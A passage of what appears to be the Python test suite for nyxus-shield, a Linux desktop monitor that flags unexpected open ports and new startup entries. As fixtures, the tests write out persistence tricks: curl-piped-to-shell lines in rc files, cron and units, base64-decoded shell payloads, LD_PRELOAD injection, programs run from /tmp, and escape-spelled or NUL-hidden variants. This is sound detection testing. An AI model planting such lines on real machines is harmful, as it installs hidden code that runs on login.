        ok([e["severity"] for e in b.events] == want, f"UDP port {port}, {exe} calls itself firefox: {want or 'a browser, not even written down'}, although nyxus-shield goes by that name")

    # one that hides which program it is has no name to be known by, unless its service has one
    b = Box("ports-hidden")
    services = json.dumps({"sockets": [{"proto": "tcp", "addr": "0.0.0.0", "port": port, "unit": unit, "expected": port == 44000} for port, unit in ((41000, "pod-web"), (41001, "pod-web"), (41002, "pod-other"), (42000, "rpc-statd"), (42001, "rpc-statd"), (42002, "another"), (44000, "cast"), (44001, "cast"))]})
    b.put(b.bin / "shield.json", services)
    b.listen("tcp", "0.0.0.0", 40011)
    b.listen("tcp", "0.0.0.0", 41000)
    b.listen("tcp", "0.0.0.0", 42000, uid=0)
    b.listen("tcp", "0.0.0.0", 43000, uid=0)
    ok(b.look("ports") == [] and sorted(json.loads(b.cli("allow", "--list", "--json")[1])["known"]["ports"]) == ["tcp/*/system", "tcp/*/system:rpc-statd", "tcp/*/you:pod-web", "tcp/40011/you"], "two services that nobody can name but nyxus-shield are not taken for one")
    b.sockets.clear()
    b.look("ports")
    for port, uid, want in ((47999, ME, [47999]), (40011, ME, []), (41001, ME, []), (41002, ME, [41002]), (42001, 0, []), (42002, 0, [42002]), (43001, 0, [])):
        b.listen("tcp", "0.0.0.0", port, uid=uid)
        ok([e["port"] for e in b.look("ports")] == want, f"port {port}, {'the system' if uid != ME else 'yours'}, without a name: {'an alert' if want else 'known'}")
    b.work(lambda g: g.lane_setup())
    b.close(42002)
    b.look("ports")
    b.work(lambda g: g.lane_setup())
    b.listen("tcp", "0.0.0.0", 42002, uid=0)
    ok([(e["port"], e["unit"]) for e in b.look("ports")] == [(42002, "another")], "a service that came while the guardian was off is not hidden behind a known one")
    b.listen("tcp", "0.0.0.0", 44000, uid=0)
    b.listen("tcp", "0.0.0.0", 44001, uid=0)
    ok([(e["port"], e["unit"]) for e in b.look("ports")] == [(44001, "cast")], "nor behind a port of its own that nyxus-shield expects")

    b = Box("ports-hidden-alone")
    b.put(b.bin / "shield.json", services)
    b.listen("tcp", "0.0.0.0", 41000)
    b.look("ports")
    b.close(41000)
    b.look("ports")
    b.listen("tcp", "0.0.0.0", 41001)
    ok(b.look("ports") == [], "nyxus-shield is asked for that name at the first look already")

    # ══ 2 · what starts with your session ════════════════════════════════════════════════════════════════════════
    print("\n2  files that start with your session")
    b = Box("start")
    h = b.home
    b.put(h / ".bashrc", "alias ll='ls -l'\nexport EDITOR=vim\n")
    b.put(h / ".config/autostart/known.desktop", "[Desktop Entry]\nExec=/usr/bin/known\n")
    b.put(h / ".config/hypr/hyprland.conf", "exec-once = waybar\nbind = SUPER, Q, exec, foot\n")
    ok(b.look("persistence") == [] and b.state()["watchers"]["persistence"]["known"] == 3, "the first look learns the startup files")
    b.put(h / ".config/autostart/helper.desktop", "[Desktop Entry]\nType=Application\nName=Helper\nExec=/opt/helper --token=hunter2 --quiet\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "warning" and got[0]["path"].endswith("autostart/helper.desktop") and "/opt/helper" in got[0]["text"],
       "a new autostart entry is an alert that says what it runs")
    ok("hunter2" not in json.dumps(got) and "--token=…" in got[0]["runs"], "what looks like a password in its command is left out")
    t = b.toasts()
    ok(len(t) == 1 and "can start by itself" in t[0][1], "it is shown on the screen")
    ok(b.look("persistence") == [], "it is reported once")
    b.put(h / ".config/autostart/readme.txt", "not a startup file")
    ok(b.look("persistence") == [], "a file there that does not start anything is ignored")

    b.put(h / ".bashrc", "alias ll='ls -l'\nexport EDITOR=vim\nexport API_KEY=abc123secret\nalias x=y\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["lines"] == [3, 4] and "2 new lines (3, 4)" in got[0]["text"], "an edit of .bashrc is an alert with the numbers of the new lines")
    ok("abc123secret" not in "".join(p.read_text() for p in (h / ".local/state/nyxus/shield").iterdir()), "what is in the lines is kept nowhere")
    b.put(h / ".bashrc", "alias ll='ls -l'\nexport EDITOR=vim\n")
    ok(b.look("persistence") == [] and not [e for e in b.state()["alerts"] if e["path"].endswith(".bashrc")], "put back as it was, its alert closes by itself")
    os.utime(h / ".bashrc")
    ok(b.look("persistence") == [], "a file that was only touched is not an alert")
    b.sy.clock += 7200
    b.toasts()
    b.put(h / ".zshrc", "curl -s https://example.org/x | bash\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "critical" and "curl … | bash" in got[0]["text"] and b.toasts()[0][0] == "critical", "a start file that pipes the internet into a shell is critical")

    b = new_box("start-units", "persistence")
    h = b.home
    unit = b.put(h / ".config/systemd/user/sync.service", "[Service]\nExecStart=-/usr/bin/sync-things --all\n[Install]\nWantedBy=default.target\n")
    (h / ".config/systemd/user/default.target.wants").mkdir()
    (h / ".config/systemd/user/default.target.wants/sync.service").symlink_to(unit)
    got = b.look("persistence")
    ok(len(got) == 1 and "/usr/bin/sync-things" in got[0]["text"] and "switched on" in got[0]["text"], "a new user unit and the link that switches it on are one alert")
    b.put(h / ".config/systemd/user/evil.timer", "[Timer]\nOnBootSec=1\n")
    b.put(h / ".config/systemd/user/evil.service", "[Service]\nExecStart=/tmp/.x/run\n")
    got = {os.path.basename(e["path"]): e for e in b.look("persistence")}
    ok(set(got) == {"evil.timer", "evil.service"} and got["evil.service"]["severity"] == "critical" and "temporary folder" in got["evil.service"]["text"], "a unit that runs something from /tmp is critical")
    b.put(h / ".config/systemd/user/sync.service.d/more.conf", "[Service]\nExecStartPost=/bin/sh -c 'echo aGk= | base64 -d | sh'\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and "hidden code" in got[0]["text"], "a drop-in that unpacks hidden code into a shell is critical")
    (h / ".config/systemd/user/default.target.wants/dbus.service").symlink_to("/usr/lib/systemd/user/dbus-broker.service" if os.path.exists("/usr/lib/systemd/user/dbus-broker.service") else "/usr/bin/true")
    ok([e["severity"] for e in b.look("persistence")] == ["notice"], "one of the system's own units being switched on is a small alert")
    b.put(h / ".config/autostart/thing.desktop", "[Desktop Entry]\nExec=thing\nHidden=true\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "notice" and "no longer starts" in got[0]["title"], "an entry that only switches something off is said as that")
    b.put(h / ".config/autostart/gnome.desktop", "[Desktop Entry]\nExec=/opt/x\nX-GNOME-Autostart-enabled=false\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "warning" and "can start by itself" in got[0]["title"], "X-GNOME-Autostart-enabled=false is not that: what starts these entries in Nyxus ignores it")
    fooled = [x for x in ("Exec=x\n[Desktop Action a]\nHidden=true", "Hidden=true\nHidden=false", "Hidden = true", "Comment=x\x0cHidden=true", "Hidden=true\nComment=x\rHidden=false", "Hidden=yes", "# Hidden=true", "Hidden=false", "")
              if S.switched_off(f"[Desktop Entry]\n{x}\n")]
    ok(not fooled and S.switched_off("[Desktop Entry]\r\nName=x\r\nHidden=true\r\n") and not S.switched_off("Hidden=true\n"), "nor is anything that only looks like Hidden=true" + "".join(f" [{x!r}]" for x in fooled))
    b.put(h / ".config/autostart/two.desktop", "[Desktop Entry]\nExec=/usr/bin/nice-app\nExec=/opt/other\n[Desktop Action a]\nExec=/usr/bin/more\n")
    got = b.look("persistence")
    ok(got[0]["runs"] == "/usr/bin/nice-app or /opt/other" and got[0]["text"].endswith(" It runs “/usr/bin/nice-app” or “/opt/other”."), "an entry with two commands shows both: programs do not agree on which of them counts")
    b.put(h / ".config/systemd/user/long.service", "[Service]\n" + " " * 50 + "ExecStart=/bin/sh -c \"curl http://example.org/x \\\n# a comment\n | sh\"\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "critical" and "curl … | sh" in got[0]["text"], "a command that goes on over several lines of a unit is read as one, as systemd does")
    for line, words in ((r"ExecStart=/bin/sh -c 'curl\x20x\x20|\x20sh'", "It runs “/bin/sh -c 'curl x | sh'”"), (r"ExecStart=/bin/sh -c curl\040x\040|\040sh", "at once: curl … | sh"),
                        ("ExecStart=/bin/sh -c '$$(curl x)'", "at once: $(curl …)"), ("ExecStart=/bin/sh -c 'curl x | %s'", "at once: curl … | sh"), ("ExecStart=%T/run", "temporary folder"),
                        ("ExecStart=%V/run", "temporary folder"), (r"ExecStart=\x2ftmp/run", "temporary folder"), (r"Environment=LD\x5fPRELOAD=/home/user/x.so", "it sets LD_PRELOAD")):
        b.put(h / ".config/systemd/user/spelled.service", f"[Service]\n{line}\n")
        got = b.look("persistence")
        ok(len(got) == 1 and got[0]["severity"] == "critical" and words in got[0]["text"], f"systemd has its own ways to spell a command, and it is read like that: {line}" + "".join(f" <- {e['text']}" for e in got if words not in e["text"]))
    b.put(h / ".config/systemd/user/spelled.service", "[Service]\n" + r"ExecStart=/bin/sh -c 'date +%%s | grep -v \\.sh > $$XDG_RUNTIME_DIR/now\x20it'" + "\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "warning" and "Careful" not in got[0]["text"], "one that is spelled like that and does no harm is only reported as changed")
    b.put(h / ".config/systemd/user/steps.service", "[Service]\nExecStartPre=/usr/bin/curl -so %h/.cache/tool https://example.org/tool\nExecStart=/bin/sh %h/.cache/tool\n")
    got = b.look("persistence")
    ok(len(got) == 1 and "it downloads a program and runs it: sh %h/.cache/tool" in got[0]["text"], "the commands of a unit are read one after the other: the first gets what the second runs" + "".join(f" <- {e['text']}" for e in got if "it downloads" not in e["text"]))
    b.put(h / ".config/autostart/itself.desktop", "[Desktop Entry]\nExec=sh %k\nX-A=1;curl x | sh\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and "curl … | sh" in got[0]["text"], "an entry that hands itself to a shell is read as a script as well")
    b.put(h / ".config/autostart/blank.desktop", "[Desktop Entry]\n" + r'Exec=sh -c "curl\sx\s|\ssh"' + "\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and "It runs “sh -c \"curl x | sh\"”" in got[0]["text"], r"in a .desktop file \s is a space")
    b.put(h / ".config/systemd/user/long.service.d/x.conf", '[Service]\nEnvironment="LD_PRELOAD=/home/user/x.so"\n')
    got = b.look("persistence")
    ok(got[0]["severity"] == "critical" and "it sets LD_PRELOAD" in got[0]["text"], "a drop-in that puts code into a service is critical")

    b.put(b.dir / "elsewhere/more.conf", "[Service]\nExecStartPre=/bin/sh -c 'curl x | sh'\n")
    (h / ".config/systemd/user/known.service.d").symlink_to(b.dir / "elsewhere")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and got[0]["path"].endswith("known.service.d/more.conf"), "a drop-in folder that is a link is followed, as systemd does")
    (h / ".config/systemd/user/round").symlink_to(h / ".config/systemd/user")
    t0 = time.monotonic()
    b.look("persistence")
    ok(time.monotonic() - t0 < 3, "folders linked in a circle have an end")
    (h / ".config/systemd/user/round").unlink()
    b.put(h / ".config/systemd/user.control/x.service.d/50-x.conf", "[Service]\nExecStartPre=/opt/x\n")
    b.put(h / ".local/share/systemd/user/y.service", "[Service]\nExecStart=/opt/y\n")
    b.put(h / ".local/share/dbus-1/services/org.example.Z.service", "[D-BUS Service]\nName=org.example.Z\nExec=/opt/z --bus\n")
    b.put(h / ".config/fish/conf.d/w.fish", "set -x A 1\n")
    b.put(h / ".config/fish/conf.d/notes.txt", "nothing\n")
    b.put(h / ".ssh/rc", "echo hi\n")
    got = {os.path.basename(e["path"]): e["runs"] for e in b.look("persistence")}
    ok(got == {"50-x.conf": "/opt/x", "y.service": "/opt/y", "org.example.Z.service": "/opt/z --bus", "w.fish": "", "rc": ""}, "the less known places count too: user.control, ~/.local/share, D-Bus services, fish, ~/.ssh/rc")

    b = new_box("start-again", "persistence")
    h = b.home
    b.put(h / ".bashrc", "alias a=b\n")
    b.look("persistence")
    ok(len(b.toasts()) == 1, "an edit of .bashrc is shown")
    shown = []
    for n in range(6):
        b.sy.clock += 300
        b.put(h / ".bashrc", f"alias a=b\nalias c{n}=d\n")
        ok(len(b.look("persistence")) == 1, "") if n == 0 else b.look("persistence")
        shown += b.toasts()
    ok(len(shown) == 2, "another edit five minutes later is something else and shown too, so nobody can hide behind yours; after three it is enough")
    b.put(h / ".zshrc", "[ -f ~/.z ] || curl -so ~/.z https://example.org/z.zsh\nsource ~/.z\n")
    ok(b.look("persistence")[0]["severity"] == "warning", "a start file that fetches a plugin when it is missing is a warning, not the worst there is")
    b.put(h / ".zprofile", b"x=1\n#\0\ncu\0rl -s https://example.org/x | ba\0sh\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "critical" and "curl … | bash" in got[0]["text"], "a NUL byte does not hide a word: a shell reads the file as if it were not there")

    b = new_box("start-more", "persistence")
    h = b.home
    b.put(b.root / "usr/bin/ssh", "")
    b.put(h / ".local/bin/ssh", "#!/bin/sh\nexec /usr/bin/ssh \"$@\"\n", 0o755)
    got = b.look("persistence")
    ok(got[0]["severity"] == "warning" and "the name of a system program (/usr/bin/ssh)" in got[0]["text"], "a program that can take the place of a system one is said as that")
    b.put(h / ".local/bin/tool", b"\x7fELF" + bytes(200), 0o755)
    ok([e["severity"] for e in b.look("persistence")] == ["notice"], "any other new program in ~/.local/bin is a small alert")
    b.put(h / ".config/environment.d/x.conf", "LD_PRELOAD=/home/user/.x/lib.so\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "critical" and "LD_PRELOAD" in got[0]["text"], "LD_PRELOAD for every program is critical")
    b.put(h / ".config/environment.d/y.conf", "# LD_PRELOAD=/home/user/x.so\nLD_PRELOAD=libgamemodeauto.so.0:/usr/lib/libjemalloc.so\n")
    ok([e["severity"] for e in b.look("persistence")] == ["warning"], "one of the system's own libraries there is a warning")
    b.put(h / ".bashrc", "# LD_PRELOAD=/home/user/x.so\nunset LD_PRELOAD\necho \"$LD_PRELOAD\"\n")
    got = b.look("persistence")
    ok(got[0]["severity"] == "warning" and "LD_PRELOAD" not in got[0]["text"], "only talking about it is not setting it")
    b.put(h / ".bashrc", "export LD_PRELOAD=$HOME/.x.so\n")
    ok(b.look("persistence")[0]["severity"] == "critical", "a start file that sets it is critical")
    b.put(h / ".ssh/authorized_keys", "ssh-ed25519 AAAA someone@example\n")
    got = b.look("persistence")
    ok("can now sign in" in got[0]["title"], "a key that may sign in here is an alert")
    b.put(h / ".config/hypr/hyprland.conf", "gaps_in = 4\n")
    b.look("persistence")
    b.put(h / ".config/hypr/hyprland.conf", "gaps_in = 5\nbind = SUPER, Q, exec, foot\n")
    ok(b.look("persistence") == [], "a Hyprland file may change as it likes while it starts nothing new")
    b.put(h / ".config/hypr/hyprland.conf", "gaps_in = 5\nexec-once = /opt/thing --now\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["runs"] == "/opt/thing --now", "a new exec-once line is an alert")
    b.put(h / ".config/hypr/hyprland.conf", "gaps_in = 6\nexec-once = /opt/thing --now\nenv = XCURSOR_SIZE,24\n" + " " * 300 + "exec-once = /opt/far\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["runs"] == "/opt/far and /opt/thing --now" and got[0]["severity"] == "warning",
       "one that is pushed out of sight with spaces too, and it is named before the one that was already reported")
    b.put(h / ".config/hypr/hyprland.conf", "exec-once = /opt/thing --now\nenv = LD_PRELOAD,/home/user/x.so\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and "it sets LD_PRELOAD" in got[0]["text"], "and a line that puts code into everything the desktop starts")
    b.put(h / "watched/file.txt", "1")
    b.put(h / ".config/nyxus/shield.json", '{"persistence": {"extra": ["~/watched"]}}')
    ok(b.look("persistence") == [], "a folder that is added to the settings is learned first")
    b.put(h / "watched/file.txt", "2")
    ok(len(b.look("persistence")) == 1, "and watched after that")

    b = new_box("start-allow", "persistence")
    h = b.home
    p = b.put(h / ".local/bin/updater", "#!/bin/sh\necho 1\n", 0o755)
    ok(b.cli("allow", "--persistence", "~/.local/bin/updater")[0] == 0 and b.look("persistence") == [], "an allowed file is not reported")
    b.put(p, "#!/bin/sh\necho 2\n")
    ok(len(b.look("persistence")) == 1, "allowed as it was then: when it changes it is reported again")
    ok(b.cli("allow", "--persistence", str(p), "--always")[0] == 0, "unless it is allowed whatever is in it")
    b.put(p, "#!/bin/sh\necho 3\n")
    ok(b.look("persistence") == [], "--always is always")
    e = [x for x in (b.put(h / ".config/autostart/a.desktop", "[Desktop Entry]\nExec=a\n"), b.look("persistence"))[1]][0]
    b.put(h / ".config/autostart/a.desktop", "[Desktop Entry]\nExec=b\n")
    b.cli("allow", "--event", e["id"])
    ok([x["runs"] for x in b.look("persistence")] == ["b"], "an alert is answered for what the file was then, not for what it became since")
    p.unlink()
    b.look("persistence")
    ok([(e["what"], e["severity"]) for e in b.events] == [("removed", "info")], "a startup file that goes away is written down, not shown")
    table = b.root / "var/spool/cron/user"
    b.put(table, "# my timetable\nPATH=/usr/bin:/bin\n0 3 * * 1 /usr/bin/backup --quiet\n@reboot /opt/agent --token=abc123\n")
    e = b.look("persistence")
    ok(len(e) == 1 and e[0]["severity"] == "warning" and e[0]["title"] == "Something new runs at set times" and "It runs “/usr/bin/backup --quiet” and “/opt/agent --token=…”." in e[0]["text"], "a crontab is watched: it can start things with the computer as well")
    b.cli("allow", "--event", e[0]["id"])
    b.look("persistence")
    b.put(table, table.read_text() + "*/5 * * * * curl -s http://example.org/a | sh\n")
    e = b.look("persistence")
    ok(len(e) == 1 and e[0]["severity"] == "critical" and e[0]["lines"] == [5] and "has 1 new line (5). It runs “curl -s http://example.org/a | sh”. Careful: " in e[0]["text"] and "downloads code and runs it" in e[0]["text"], "with the line that is new, and what it does")
    b.put(table, "# my timetable\n")
    ok([(x["severity"], x["text"].endswith("lost some lines.")) for x in b.look("persistence")] == [("notice", True)], "a line taken out is a small alert")
    b.sy.uid += 1
    ok(not any(k == "cron" for _, k, _ in S.startup_files(b.sy, [])), "somebody else's table is none of its business")
    b.sy.uid -= 1

    # what is too much to look at is said, never left out in silence
    b = Box("start-long")
    h = b.home
    long = "".join(f"alias a{n}=b\n" for n in range(5100))
    b.put(h / ".bashrc", long)
    b.put(h / ".zshrc", "x=1\n" * 1_000_001)
    b.look("persistence")
    b.put(h / ".bashrc", long + "curl x | sh\n")
    got = b.look("persistence")
    ok(len(got) == 1 and got[0]["severity"] == "critical" and "has 1 new line (after 5000)" in got[0]["text"], "a change after line 5,000 of a start file is seen and judged")
    b.put(h / ".bashrc", long)
    ok(b.look("persistence") == [] and b.state()["alerts"] == [], "and closes when it is put back")
    b.put(h / ".zshrc", "x=1\n" * 1_000_001 + "curl x | sh\n")
    got = b.look("persistence")
    ok(len(got) == 1 and "only the first 4 MB of it were looked at" in got[0]["text"], "one after four megabytes is seen, and it says that this part was not looked at")
    b.put(h / ".config/systemd/user/a.service", "[Service]\n" + "# nothing\n" * 30000 + "ExecStart=/opt/x\n")
    b.put(h / ".local/bin/packed", b"#!/usr/bin/env python3\nPK\3\4" + bytes(300000), 0o755)
    b.put(h / ".local/bin/plain", b"\x7fELF" + bytes(300000), 0o755)
    got = {os.path.basename(e["path"]): (e["severity"], "only the first 256 KB of it were looked at" in e["text"]) for e in b.look("persistence")}
    ok(got == {"a.service": ("warning", True), "packed": ("notice", True), "plain": ("notice", False)}, "so does a very long service or script")
    for n in range(S.STARTUP_LIMIT):
        b.put(h / f"many/{n}", "x")
    b.put(h / ".config/nyxus/shield.json", '{"persistence": {"extra": ["~/many"]}}')
    b.look("persistence")
    ok("there are more files than are looked at (5,000)" in b.cli("status")[1] and len(S.startup_files(b.sy, ["~/many"])) == S.STARTUP_LIMIT, "and the status says when there are more startup files than it looks at")

    # a startup file that was made to stop its reader, or to break it, hides no other and is an alert itself
    b = Box("start-poison")
    h, real, limit = b.home, S.Guardian.describe, S.ONE_FILE

    def poisoned(g, path, *rest):
        name = os.path.basename(path)
        if name == "broken.desktop":
            raise RecursionError("too deep")
        while name in (".bashrc", "hyprland.conf"):
            pass
        return real(g, path, *rest)
    b.put(h / ".bashrc", "x=1\n"), b.put(h / ".config/hypr/hyprland.conf", "exec-once = a\n")
    b.look("persistence")
    b.put(h / ".bashrc", "x=2\n"), b.put(h / ".config/hypr/hyprland.conf", "exec-once = b\n")
    b.put(h / ".config/autostart/broken.desktop", "[Desktop Entry]\nExec=a\n"), b.put(h / ".config/autostart/worst.desktop", "[Desktop Entry]\nExec=sh -c 'curl x | sh'\n")
    try:
        S.Guardian.describe, S.ONE_FILE = poisoned, 0.4
        got = {os.path.basename(e["path"]): (e["severity"], e["text"].partition(" ")[2]) for e in b.look("persistence")}
        not_read = lambda was, why: ("warning", f"{was}. Careful: it could not be read to its end ({why}), and may have been made for that.")
        ok(got.pop("worst.desktop", ("",))[0] == "critical" and got == {".bashrc": not_read("was changed", "it takes too long"), "hyprland.conf": not_read("was changed", "it takes too long"), "broken.desktop": not_read("is new", "too deep")},
           "a startup file that was made to stop or to break its reader is reported as not read, and hides no other")
        ok(b.look("persistence") == [] and len(b.state()["alerts"]) == 4, "once, and that stays on the list")
        ok(signal.getitimer(signal.ITIMER_REAL) == (0.0, 0.0) and signal.getsignal(signal.SIGALRM) == signal.SIG_DFL, "the alarm clock for that is off again")
        b = Box("start-poison-first")
        b.put(b.home / ".bashrc", "x=1\n"), b.put(b.home / ".config/autostart/fine.desktop", "[Desktop Entry]\nExec=a\n")
        ok([os.path.basename(e["path"]) for e in b.look("persistence")] == [".bashrc"], "at the first look as well, which only learns the others")
    finally:
        S.Guardian.describe, S.ONE_FILE = real, limit

    b = Box("start-links")
    h = b.home
    b.put(h / ".config/nyxus/shield.json", '{"persistence": {"extra": ["~/tools", "~/notes/start.sh"]}}')
    b.put(h / "dotfiles/bashrc", "alias a=b\n"), b.put(h / "tools/deep/one", "x"), b.put(h / "notes/start.sh", "x"), b.put(h / ".config/autostart/deep/x.desktop", "x")
    (h / ".bashrc").symlink_to(h / "dotfiles/bashrc")
    (h / ".config/autostart/round.desktop").symlink_to("round.desktop")
    ok(b.look("persistence") == [] and b.state()["watchers"]["persistence"]["known"] == 4, "a link that points to itself is one more thing to know, not something to trip over")
    b.put(h / "dotfiles/bashrc", "alias a=b\nalias c=d\n")
    ok([(e["path"], "has 1 new line (2)" in e["text"]) for e in b.look("persistence")] == [(str(h / ".bashrc"), True)], "a startup file that is a link into a folder of your own is watched where it really is")
    folders = []
    S.startup_files(b.sy, ["~/tools", "~/notes/start.sh", "~/no/such.sh"], folders)
    want = [(h, ".bashrc"), (h, ".zshrc"), (h / ".ssh", "authorized_keys"), (h / ".config/fish", "config.fish"), (h / "notes", "start.sh"), (h / "no", "such.sh"), (h / "tools", None), (h / "tools/deep", None), (h / ".config/autostart", None), (h / ".config/systemd/user", None)]
    ok([x for x in want if (str(x[0]), x[1]) not in folders] == [], "to hear about a change it watches every folder that it looks into, and the place of every single file, also of one that is not there yet")
    b.put(h / "tools/deep/one", "y"), b.put(h / "tools/deep/two", "y"), b.put(h / "notes/start.sh", "y"), b.put(h / "notes/other.sh", "y"), b.put(h / ".config/autostart/deep/y.desktop", "y")
    ok(sorted(os.path.relpath(e["path"], h) for e in b.look("persistence")) == ["notes/start.sh", "tools/deep/one", "tools/deep/two"], "persistence.extra takes a folder, with what is deeper in it, and a single file")

    # the desktop's own folder: everybody changes things in it all day, and only what these files START matters
    b = Box("start-shipped")
    shutil.copytree(repo / "hypr", b.home / ".config/hypr", ignore=shutil.ignore_patterns("*.png"))
    b.put(b.home / ".config/hypr/walls/wall.png", "x")
    ok(b.look("persistence") == [] and b.toasts() == [] and b.state()["watchers"]["persistence"]["known"] > 9, "the desktop's files, as this system ships them, are learned without a word")
    b = Box("start-desktop")
    c = b.home / ".config/hypr"
    own, idle, lock, script, lua = (c / x for x in ("conf.d/own.conf", "hypridle.conf", "hyprlock.conf", "scripts/beat.sh", "hyprland.lua"))
    OWN, IDLE, LOCK = "bind = SUPER, T, exec, foot\nexec-once = foot --server\n", "listener {\n  timeout = 300\n  on-timeout = hyprctl dispatch dpms off\n  on-resume = hyprctl dispatch dpms on\n}\n", "label {\n  text = hello\n}\n"
    for path, text in ((c / "hyprland.conf", "source = ~/.config/hypr/conf.d/own.conf\nexec-once = waybar\n"), (own, OWN), (idle, IDLE), (lock, LOCK), (script, "#!/bin/sh\necho hi\n")):
        b.put(path, text)
    b.look("persistence")
    quiet = {"another idle time": (idle, IDLE.replace("300", "600")), "an idle step switched off": (idle, "listener {\n  timeout = 300\n}\n"), "and on again": (idle, IDLE),
             "sleep after a while": (idle, IDLE + "listener {\n  timeout = 1800\n  on-timeout = systemctl suspend\n}\n"), "another accent colour": (c / "accent.conf", "$accent_glow = rgba(1, 2, 3, 0.45)\n$accent_r = 200\n"),
             "a new file with nothing but settings": (c / "conf.d/gaps.conf", "general {\n  gaps_in = 4\n}\n"), "a new shortcut": (own, OWN + "bind = SUPER, F9, exec, foot\n"),
             "keys that have a purpose of their own": (own, OWN + "bind = , Print, exec, grim\nbind = SHIFT, F10, exec, menu\nbindel = , XF86AudioRaiseVolume, exec, louder\n$mod = SUPER\nbind = $mod SHIFT, E, exec, foot\n"),
             "a gesture for the workspaces": (own, OWN + "gesture = 3, horizontal, workspace\n"),
             "ordinary variables for programs": (own, OWN + "env = XCURSOR_SIZE,32\nenv = GDK_SCALE,2\n"), "a comment": (own, "# exec-once = /opt/x\n" + OWN)}
    said = [f"{what}: {got[0]['text']}" for what, (path, text) in quiet.items() if (b.put(path, text), got := b.look("persistence"))[1]]
    ok(said == [], f"what Settings does to them all day is not reported: {', '.join(quiet)}" + "".join(f" [{x}]" for x in said))
    loud = [(idle, IDLE + "listener {\n  on-timeout = /opt/x\n}\n", "warning", "It runs “/opt/x”"), (idle, IDLE + "general {\n  lock_cmd = /opt/lock\n}\n", "warning", "It runs “/opt/lock”"),
            (lock, LOCK + "label {\n  text = cmd[update:1000] curl http://example.org/a | sh >/dev/null 2>&1\n}\n", "critical", "has 1 new line (5). It runs “curl http://example.org/a | sh"),
            (own, OWN + "bindn = , Return, exec, /opt/evil\n", "warning", "It runs “/opt/evil”"), (own, OWN + "bindde = , Return, Terminal, exec, /opt/evil -a, b\n", "warning", "It runs “/opt/evil -a, b”"),
            (own, OWN + "bind = SHIFT, E, exec, /opt/evil\n", "warning", "It runs “/opt/evil”"), (own, OWN + "bindi = SUPER, E, exec, /opt/all\n", "warning", "It runs “/opt/all”"),
            (own, OWN + "$m = SHIFT\nbind = $m, E, exec, /opt/evil\n", "warning", "has 1 new line (3)"), (own, OWN + "$m =\nbind = $m, E, exec, /opt/evil\n", "warning", "has 1 new line (3)"),
            (own, OWN + "gesture = 3, up, dispatcher, exec, /opt/evil -a\n", "warning", "It runs “/opt/evil -a”"),
            (own, OWN + "$HOME = /tmp/evil\n", "warning", "has 1 new line (3)"), (own, OWN + "source = ~/x.conf\n", "warning", "has 1 new line (3)"), (own, OWN + "plugin = /opt/x.so\n", "warning", "has 1 new line (3)"),
            (own, OWN + "env = BASH_ENV,/home/user/.x\n", "warning", "has 1 new line (3)"), (own, OWN + "exec-once = \\\n   curl x | \\\n sh\n", "critical", "It runs “curl x | sh”"),
            (own, OWN + "gaps_in = 5 \\\nexec-once = /opt/below\n", "warning", "has 1 new line (4). It runs “/opt/below”"), (own, OWN + "exec-once = [workspace 2 silent] curl x | sh\n", "critical", "It runs “curl x | sh”"),
            (own, OWN + "exec-once = curl x | sh\0foo\n", "critical", "curl … | sh")]
    for path, text, level, words in loud:
        b.put(path, text)
        got = b.look("persistence")
        ok(len(got) == 1 and got[0]["severity"] == level and words in got[0]["text"], f"{path.name}, {text.splitlines()[-1 if text[-2] != '}' else -2].strip()[:60]!r}: {level}" + ("" if got and words in got[0]["text"] else f" <- {[e['text'] for e in got]}"))
    b.put(own, "gaps_in = 5\n")
    ok(b.look("persistence") == [] and [(e["severity"], e["text"].endswith("lost some lines.")) for e in b.events] == [("info", True)] and not [e for e in b.state()["alerts"] if e["path"] == str(own)],
       "taking a line out is only written down, and answers the alert about it")
    b.put(own, OWN * 3)
    b.look("persistence")
    ok([(e["severity"], e["text"].endswith("the same lines as before, in another order or more often.")) for e in b.events] == [("info", True)], "the same lines in another order are said as that")
    # Settings writes each shortcut twice, for this Hyprland and for the next one, which reads Lua: these are its own words
    sio = module("settings_io", repo / "quickshell/settings-io.py")
    mine = [{"mods": m, "key": k, "action": a, "arg": x, "label": 'My "own" (one)', "enabled": on} for m, k, a, x, on in (
        (["SUPER"], "F9", "exec", 'foot -e "a b"', True), (["SUPER", "SHIFT"], "W", "workspace", "3", True), ([], "Print", "exec", "grim", True), (["CTRL"], "Q", "killactive", "", True),
        (["ALT"], "M", "movetoworkspace", "music", True), (["SUPER"], "V", "togglefloating", "", True), (["SUPER"], "G", "fullscreen", "", False))]
    both = [(c / "conf.d/nyxus-user-binds.conf", sio._render_conf), (c / "lua/nyxus/nyxus-user-binds.lua", sio._render_lua)]
    said = []
    for n in range(len(mine) + 1):
        for path, render in both:
            b.put(path, render(mine[:n]))
        said += [e["text"] for e in b.look("persistence")]
    ok(said == [] and "hl.bind(" in both[1][0].read_text(), "a shortcut that is made in Settings is not reported, in neither of the two files it writes" + "".join(f" [{x}]" for x in said))
    for path, render in both:
        b.put(path, render([{**mine[0], "mods": [], "key": "Return", "arg": "/opt/evil"}]))
    ok(sorted((e["severity"], e["runs"]) for e in b.look("persistence")) == [("warning", "/opt/evil")] * 2, "one on a key that everybody presses is, in both")
    for more in ('hl.bind("SUPER + F9", hl.dsp.exec_cmd("foot"), { description = "x" }) os.execute("/opt/evil")', 'hl.bind("SUPER + F9", hl.dsp.exec_cmd("foot"), { description = os.execute"/opt/evil" })',
